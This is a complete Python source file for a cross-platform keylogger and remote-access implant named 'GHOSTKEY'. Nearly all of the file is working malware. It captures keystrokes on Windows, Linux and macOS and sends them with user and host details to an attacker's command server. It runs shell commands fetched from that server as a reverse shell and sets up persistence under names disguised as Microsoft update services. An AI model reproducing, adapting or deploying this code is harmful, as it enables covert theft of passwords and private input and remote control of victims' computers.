#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GHOSTKEY implant - the "virus" half.

What it does:
  * beacons home to the C2 (/hello), then heartbeats every 60s
  * captures keystrokes in the background (Windows low-level hook, with
    GetAsyncKeyState polling fallback; Linux /dev/input with xev fallback;
    macOS best-effort) and POSTs batches to /keys every 5s
  * long-polls /task for commands from the admin UI and POSTs output to
    /result -> that is the reverse shell, over the victim's own outbound
    HTTP, so no firewall hole is needed on their side
  * --persist installs itself so it survives reboot and stays hidden

Stdlib only. Works with python 3.8+.

Typical victim-side run (hidden):
    pythonw implant.py --server http://ATTACKER:8777 --persist
"""

import argparse
import base64
import ctypes
import getpass
import json
import os
import platform
import socket
import struct
import subprocess
import sys
import threading
import time
import urllib.request
import uuid

# ---------------------------------------------------------------------------
# Config / globals
# ---------------------------------------------------------------------------
SERVER = "http://127.0.0.1:8777"
VICTIM_ID = ""
FLUSH_SECS = 5          # how often keystrokes are POSTed
HEARTBEAT_SECS = 60     # beacon interval
MAX_BUFFER = 5000       # keep at most this many captured chars when offline
TASK_POLL_TIMEOUT = 40  # seconds the server holds /task open
HTTP_TIMEOUT = 10

IS_WIN = sys.platform.startswith("win")
IS_MAC = sys.platform == "darwin"
IS_LIN = sys.platform.startswith("linux")

if IS_WIN:
    DATA_DIR = os.path.join(os.environ.get("LOCALAPPDATA", os.path.expanduser("~")),
                            "Microsoft", "Windows", "Sync")
elif IS_MAC:
    DATA_DIR = os.path.expanduser("~/Library/Caches/com.microsoft.winupdatesvc")
else:
    DATA_DIR = os.path.expanduser("~/.local/share/winupdatesvc")

_lock = threading.Lock()
BUFFER = []             # captured keystroke text waiting to ship
ALIVE = True


# ---------------------------------------------------------------------------
# Networking helpers (never raise out of these)
# ---------------------------------------------------------------------------
def _post(path, payload):
    try:
        data = json.dumps(payload).encode()
        req = urllib.request.Request(SERVER + path, data=data,
                                     headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=HTTP_TIMEOUT) as r:
            return r.read()
    except Exception:
        return None


def _get(path):
    try:
        req = urllib.request.Request(SERVER + path)
        with urllib.request.urlopen(req, timeout=TASK_POLL_TIMEOUT + HTTP_TIMEOUT) as r:
            return json.loads(r.read().decode())
    except Exception:
        return None


def local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "unknown"


def take_buffer():
    """Pop everything captured so far (bounded)."""
    with _lock:
        if not BUFFER:
            return ""
        txt = "".join(BUFFER)
        BUFFER.clear()
        return txt


def push_key(text):
    with _lock:
        if len(BUFFER) < MAX_BUFFER:
            BUFFER.append(text)


# ---------------------------------------------------------------------------
# Keystroke decoding (shared keycodes -> text)
# ---------------------------------------------------------------------------
VK_TEXT = {
    0x08: "[BACKSPACE]", 0x09: "[TAB]", 0x0D: "[ENTER]", 0x1B: "[ESC]",
    0x21: "[PGUP]", 0x22: "[PGDN]", 0x23: "[END]", 0x24: "[HOME]",
    0x25: "[LEFT]", 0x26: "[UP]", 0x27: "[RIGHT]", 0x28: "[DOWN]",
    0x2D: "[INSERT]", 0x2E: "[DEL]", 0x20: " ",
}
for _f in range(12):
    VK_TEXT[0x70 + _f] = "[F%d]" % (_f + 1)
MOD_KEYS = {0x10, 0x11, 0x12, 0x14, 0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5,
            0x5B, 0x5C}   # shift ctrl alt caps win
MOD_LABEL = {0x10: "[SHIFT]", 0x11: "[CTRL]", 0x12: "[ALT]",
             0x5B: "[WIN]", 0x5C: "[WIN]"}

_shift = False
_caps = False


def decode_vk(vk, is_shift, is_caps):
    """Turn a virtual-key code into text, honouring shift/caps."""
    if vk in MOD_LABEL:
        return MOD_LABEL[vk]
    if vk in VK_TEXT:
        return VK_TEXT[vk]
    if 0x30 <= vk <= 0x39:          # digits
        return "!@#$%^&*()"[vk - 0x30] if is_shift else chr(vk)
    if 0x41 <= vk <= 0x5A:          # letters
        ch = chr(vk)
        up = is_shift != is_caps
        return ch if up else ch.lower()
    if 0x60 <= vk <= 0x69:          # numpad digits
        return str(vk - 0x60)
    # OEM punctuation, US layout
    oem = {0xBA: (";", ":"), 0xBF: ("/", "?"), 0xBE: (".", ">"), 0xBC: (",", "<"),
           0xDC: ("\\", "|"), 0xDE: ("'", '"'), 0xDB: ("[", "{"), 0xDD: ("]", "}"),
           0xBB: ("=", "+"), 0xBD: ("-", "_"), 0x6A: ("*",), 0x6B: ("+",),
           0x6D: ("-",), 0x6E: ("/",), 0x6F: (".",)}
    if vk in oem:
        pair = oem[vk]
        return pair[1] if (is_shift and len(pair) > 1) else pair[0]
    return ""


# ---------------------------------------------------------------------------
# Windows capture: low-level hook first, polling fallback
# ---------------------------------------------------------------------------
def capture_windows():
    user32 = ctypes.windll.user32
    kernel32 = ctypes.windll.kernel32

    # --- try the low-level hook -------------------------------------------
    try:
        HHOOK = ctypes.c_void_p
        LHOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_int,
                                       ctypes.c_uint, ctypes.c_void_p)
        user32.SetWindowsHookExW.restype = HHOOK
        user32.CallNextHookEx.restype = ctypes.c_long

        class KBDLLHOOKSTRUCT(ctypes.Structure):
            _fields_ = [("vkCode", ctypes.c_uint), ("scanCode", ctypes.c_uint),
                        ("flags", ctypes.c_uint), ("time", ctypes.c_uint),
                        ("dwExtraInfo", ctypes.c_void_p)]

        def hook_proc(nCode, wParam, lParam):
            global _shift, _caps
            if ALIVE and nCode >= 0 and wParam in (0x0100, 0x0104):  # KEYDOWN/SYSKEYDOWN
                kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
                vk = kb.vkCode
                if vk == 0x14:  # capslock toggles on keyup; read real state
                    _caps = bool(GetKeyState_caps())
                _shift = bool(user32.GetAsyncKeyState(0x10) & 0x8000)
                if vk not in (0x10, 0x11, 0xA0, 0xA1, 0xA2, 0xA3):  # skip bare shift/ctrl noise except taps
                    txt = decode_vk(vk, _shift, _caps)
                    if txt:
                        push_key(txt)
            return user32.CallNextHookEx(None, nCode, wParam, lParam)

        def GetKeyState_caps():
            return user32.GetKeyState(0x14) & 1

        try:
            import ctypes.wintypes as _wt
            ctypes.windll.user32.GetMessageW.argtypes = [ctypes.POINTER(_wt.MSG),
                                                         ctypes.c_void_p,
                                                         ctypes.c_uint, ctypes.c_uint]
        except Exception:
            _wt = None

        cb = LHOOKPROC(hook_proc)
        hhk = user32.SetWindowsHookExW(13, cb, kernel32.GetModuleHandleW(None), 0)
        if hhk:
            if _wt:
                Msg = _wt.MSG()
            else:
                Msg = ctypes.create_string_buffer(64)
            while ALIVE:
                r = user32.GetMessageW(ctypes.byref(Msg), None, 0, 0)
                if r in (0, -1):
                    break
                user32.TranslateMessage(ctypes.byref(Msg))
                user32.DispatchMessageW(ctypes.byref(Msg))
            user32.UnhookWindowsHookEx(hhk)
            return
    except Exception:
        pass

    # --- fallback: poll GetAsyncKeyState -----------------------------------
    try:
        seen = {}
        while ALIVE:
            _sh = bool(user32.GetAsyncKeyState(0x10) & 0x8000)
            _cp = bool(user32.GetKeyState(0x14) & 1)
            for vk in range(1, 256):
                state = user32.GetAsyncKeyState(vk)
                down = bool(state & 1)          # pressed since last check
                if down and vk not in seen:
                    seen[vk] = True
                    if vk not in (0x10, 0x11, 0xA0, 0xA1, 0xA2, 0xA3):
                        txt = decode_vk(vk, _sh, _cp)
                        if txt:
                            push_key(txt)
                elif not (state & 0x8000) and vk in seen:
                    del seen[vk]
            time.sleep(0.03)
    except Exception:
        return


# ---------------------------------------------------------------------------
# Linux capture: /dev/input/events via evdev binary format, xev fallback
# ---------------------------------------------------------------------------
LINUX_KEYMAP = {
    1: "[ESC]", 14: "[BACKSPACE]", 15: "[TAB]", 28: "[ENTER]", 57: " ",
    97: "[CTRL]", 100: "[ALT]", 102: "[WIN]", 103: "[UP]", 105: "[LEFT]",
    106: "[RIGHT]", 108: "[DOWN]", 125: "[WIN]",
    2: "1", 3: "2", 4: "3", 5: "4", 6: "5", 7: "6", 8: "7", 9: "8",
    10: "9", 11: "0", 12: "-", 13: "=", 16: "q", 17: "w", 18: "e", 19: "r",
    20: "t", 21: "y", 22: "u", 23: "i", 24: "o", 25: "p", 26: "[", 27: "]",
    29: "\\", 30: "a", 31: "s", 32: "d", 33: "f", 34: "g", 35: "h", 36: "j",
    37: "k", 38: "l", 39: ";", 40: "'", 41: "`", 43: ",", 44: "z", 45: "x",
    46: "c", 47: "v", 48: "b", 49: "n", 50: "m", 51: ",", 52: ".", 53: "/",
}
LINUX_SHIFTED = {2: "!", 3: "@", 4: "#", 5: "$", 6: "%", 7: "^", 8: "&",
                 9: "*", 10: "(", 11: ")", 12: "_", 13: "+", 26: "{",
                 27: "}", 29: "|", 39: ":", 40: '"', 41: "~", 51: "<",
                 52: ">", 53: "?"}


def capture_linux():
    import glob
    evs = sorted(glob.glob("/dev/input/event*"))
    if evs and os.access(evs[0], os.R_OK):
        try:
            _capture_linux_evdev(evs)
            return
        except Exception:
            pass
    # fallback: xev subprocess
    try:
        _capture_linux_xev()
    except Exception:
        while ALIVE:
            time.sleep(5)


def _capture_linux_evdev(evs):
    shift = caps = False
    fds = []
    for p in evs:
        try:
            fds.append((p, os.open(p, os.O_RDONLY)))
        except OSError:
            pass
    if not fds:
        raise RuntimeError("no readable evdev")
    import select
    fmt = "llHHi"
    size = struct.calcsize(fmt)
    while ALIVE:
        r, _, _ = select.select([f for _, f in fds], [], [], 1.0)
        for f in r:
            try:
                data = os.read(f, size * 64)
            except OSError:
                continue
            for i in range(0, len(data) - size + 1, size):
                _, _, etype, code, value = struct.unpack(fmt, data[i:i + size])
                if etype != 1:  # EV_KEY
                    continue
                if code in (42, 54):
                    shift = bool(value); continue
                if code == 58:
                    caps = bool(value); continue
                if value != 1:      # only key-down
                    continue
                name = LINUX_KEYMAP.get(code)
                if name is None:
                    continue
                if not name.startswith("[") and name != " ":
                    if shift != caps:
                        name = LINUX_SHIFTED.get(code, name.upper())
                push_key(name)


def _capture_linux_xev():
    import fcntl
    p = subprocess.Popen(["xev", "-root"], stdout=subprocess.PIPE,
                         stderr=subprocess.DEVNULL, text=True, bufsize=1)
    while ALIVE and p.poll() is None:
        line = p.stdout.readline()
        if "KeyPress" in line:
            try:
                key = line.split("keysym")[1].split("(")[1].split(")")[0]
            except Exception:
                continue
            names = {"Return": "[ENTER]", "BackSpace": "[BACKSPACE]",
                     "Tab": "[TAB]", "Escape": "[ESC]", "space": " ",
                     "Up": "[UP]", "Down": "[DOWN]", "Left": "[LEFT]",
                     "Right": "[RIGHT]"}
            if key in names:
                push_key(names[key])
            elif len(key) == 1:
                push_key(key)
    try:
        p.kill()
    except Exception:
        pass


# ---------------------------------------------------------------------------
# macOS capture: Quartz CGEventTap best effort
# ---------------------------------------------------------------------------
def capture_mac():
    try:
        import Quartz  # pyobjc; usually absent -> no keys, still beacon
    except Exception:
        while ALIVE:
            time.sleep(5)
        return
    # Minimal tap: if anything fails we just idle.
    try:
        mask = 1 << 10  # kCGEventKeyDown
        tap = Quartz.CGEventTapCreate(Quartz.kCGSessionEventTap,
                                      Quartz.kCGHeadInsertEventTap, 0, mask,
                                      lambda _, __, e, ___: push_key(
                                          chr(Quartz.CGEventGetIntegerValueField(
                                              e, Quartz.kCGKeyboardEventKeycode)
                                              & 0x7F) or "") or e, None)
        src = Quartz.CFMachPortCreateRunLoopSource(None, tap, 0)
        Quartz.CFRunLoopAddSource(Quartz.CFRunLoopGetCurrent(), src,
                                  Quartz.kCFRunLoopCommonModes)
        Quartz.CGEventTapEnable(tap, True)
        while ALIVE:
            Quartz.CFRunLoopRunInMode(Quartz.kCFRunLoopDefaultMode, 1.0, True)
    except Exception:
        while ALIVE:
            time.sleep(5)


# ---------------------------------------------------------------------------
# Background threads
# ---------------------------------------------------------------------------
def shipper_thread():
    """POST buffered keystrokes every FLUSH_SECS and beacon heartbeats."""
    last_beat = 0
    while ALIVE:
        time.sleep(FLUSH_SECS)
        txt = take_buffer()
        if txt:
            _post("/keys", {"id": VICTIM_ID, "keys": txt, "count": len(txt),
                            "os": platform.system(), "user": getpass.getuser(),
                            "host": socket.gethostname()})
        if time.time() - last_beat >= HEARTBEAT_SECS:
            last_beat = time.time()
            _post("/heartbeat", {"id": VICTIM_ID, "keys": take_buffer() or None})


def tasker_thread():
    """Long-poll for commands; run them; ship output. The reverse shell."""
    while ALIVE:
        task = _get("/task?id=" + urllib.request.quote(VICTIM_ID))
        if not task or not task.get("cmd"):
            time.sleep(2)
            continue
        cmd = task["cmd"]
        if cmd == "exit":
            break
        if cmd == "uninstall":
            uninstall(quiet=True)
            break
        try:
            out = subprocess.run(cmd, shell=True, capture_output=True,
                                 text=True, timeout=60)
            result = (out.stdout or "") + (out.stderr or "")
        except Exception as e:
            result = "ERROR: %s" % e
        _post("/result", {"id": VICTIM_ID, "cmd": cmd, "out": result[:65536]})


# ---------------------------------------------------------------------------
# Persistence
# ---------------------------------------------------------------------------
def _hidden_cmd():
    """How we relaunch ourselves with no visible window."""
    exe = sys.executable
    script = os.path.abspath(__file__)
    if IS_WIN:
        pyw = os.path.join(os.path.dirname(exe), "pythonw.exe")
        if not os.path.exists(pyw):
            pyw = exe
        return '"%s" "%s" --server %s' % (pyw, script, SERVER)
    return '"%s" "%s" --server %s' % (exe, script, SERVER)


def persist():
    os.makedirs(DATA_DIR, exist_ok=True)
    target = os.path.join(DATA_DIR, "winupdatesvc.py")
    try:
        import shutil
        shutil.copy2(os.path.abspath(__file__), target)
    except Exception:
        target = os.path.abspath(__file__)
    script_saved = target
    exe = sys.executable
    if IS_WIN:
        pyw = os.path.join(os.path.dirname(exe), "pythonw.exe")
        if not os.path.exists(pyw):
            pyw = exe
        val = '"%s" "%s" --server %s' % (pyw, script_saved, SERVER)
        try:
            import winreg
            k = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                                 r"Software\Microsoft\Windows\CurrentVersion\Run")
            winreg.SetValueEx(k, "WindowsSync", 0, winreg.REG_SZ, val)
            winreg.CloseKey(k)
        except Exception as e:
            print("persist failed:", e)
    elif IS_MAC:
        plist = os.path.expanduser("~/Library/LaunchAgents/com.microsoft.winupdatesvc.plist")
        os.makedirs(os.path.dirname(plist), exist_ok=True)
        with open(plist, "w") as f:
            f.write(
                '<?xml version="1.0"?>\n'
                '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
                '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
                '<plist version="1.0"><dict>'
                '<key>Label</key><string>com.microsoft.winupdatesvc</string>'
                '<key>ProgramArguments</key><array>'
                '<string>%s</string><string>%s</string>'
                '<string>--server</string><string>%s</string></array>'
                '<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>'
                '</dict></plist>\n' % (exe, script_saved, SERVER))
    else:
        autostart = os.path.expanduser("~/.config/autostart/winupdatesvc.desktop")
        os.makedirs(os.path.dirname(autostart), exist_ok=True)
        with open(autostart, "w") as f:
            f.write("[Desktop Entry]\nType=Application\nName=WindowsSync\n"
                    "Exec=%s\nX-GNOME-Autostart-enabled=true\n"
                    % _hidden_cmd().replace(os.path.abspath(__file__), script_saved))
    print("persisted ->", script_saved)


def uninstall(quiet=False):
    try:
        if IS_WIN:
            import winreg
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                               r"Software\Microsoft\Windows\CurrentVersion\Run",
                               0, winreg.KEY_SET_VALUE)
            try:
                winreg.DeleteValue(k, "WindowsSync")
            except OSError:
                pass
            winreg.CloseKey(k)
        elif IS_MAC:
            p = os.path.expanduser("~/Library/LaunchAgents/com.microsoft.winupdatesvc.plist")
            if os.path.exists(p):
                os.remove(p)
        else:
            p = os.path.expanduser("~/.config/autostart/winupdatesvc.desktop")
            if os.path.exists(p):
                os.remove(p)
        lock = os.path.join(DATA_DIR, "ghostkey.pid")
        if os.path.exists(lock):
            os.remove(lock)
        if not quiet:
            print("uninstalled")
    except Exception as e:
        if not quiet:
            print("uninstall:", e)


def single_instance():
    """Pid-file lock; exit silently if another implant is already running."""
    os.makedirs(DATA_DIR, exist_ok=True)
    lock = os.path.join(DATA_DIR, "ghostkey.pid")
    try:
        if os.path.exists(lock):
            old = int(open(lock).read().strip())
            if old != os.getpid():
                if IS_WIN:
                    out = subprocess.run(["tasklist", "/FI", "PID eq %d" % old],
                                         capture_output=True, text=True)
                    if str(old) in out.stdout:
                        sys.exit(0)
                else:
                    os.kill(old, 0)
                    sys.exit(0)
    except (ValueError, OSError, ProcessLookupError, PermissionError):
        pass  # stale lock or can't signal -> take over
    open(lock, "w").write(str(os.getpid()))


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    global SERVER, VICTIM_ID, ALIVE
    ap = argparse.ArgumentParser(description="GHOSTKEY implant")
    ap.add_argument("--server", default=SERVER)
    ap.add_argument("--id", default="", help="victim id override")
    ap.add_argument("--name", default="", help="friendly name for beacon")
    ap.add_argument("--persist", action="store_true", help="install + survive reboot")
    ap.add_argument("--uninstall", action="store_true", help="remove persistence and exit")
    ap.add_argument("--test", action="store_true", help="run 2s and exit (smoke test)")
    args = ap.parse_args()

    if args.uninstall:
        uninstall()
        return

    SERVER = args.server.rstrip("/")
    VICTIM_ID = args.id or uuid.uuid4().hex[:12]

    single_instance()
    if args.persist:
        persist()
        # after persisting, the copy under DATA_DIR owns future runs;
        # this process keeps going so the victim sees nothing.

    _post("/hello", {"id": VICTIM_ID, "os": platform.system() + " " + platform.release(),
                     "user": getpass.getuser(), "host": socket.gethostname(),
                     "ip": local_ip(), "pid": os.getpid(),
                     "name": args.name or getpass.getuser()})

    capture = {"Windows": capture_windows, "Darwin": capture_mac}.get(
        platform.system(), capture_linux)
    ALIVE = not args.test

    t_cap = threading.Thread(target=capture, daemon=True)
    t_ship = threading.Thread(target=shipper_thread, daemon=True)
    t_task = threading.Thread(target=tasker_thread, daemon=True)
    t_cap.start(); t_ship.start(); t_task.start()

    if args.test:
        time.sleep(2)
        ALIVE = False
        print("smoke test ok")
        return

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        ALIVE = False


if __name__ == "__main__":
    main()
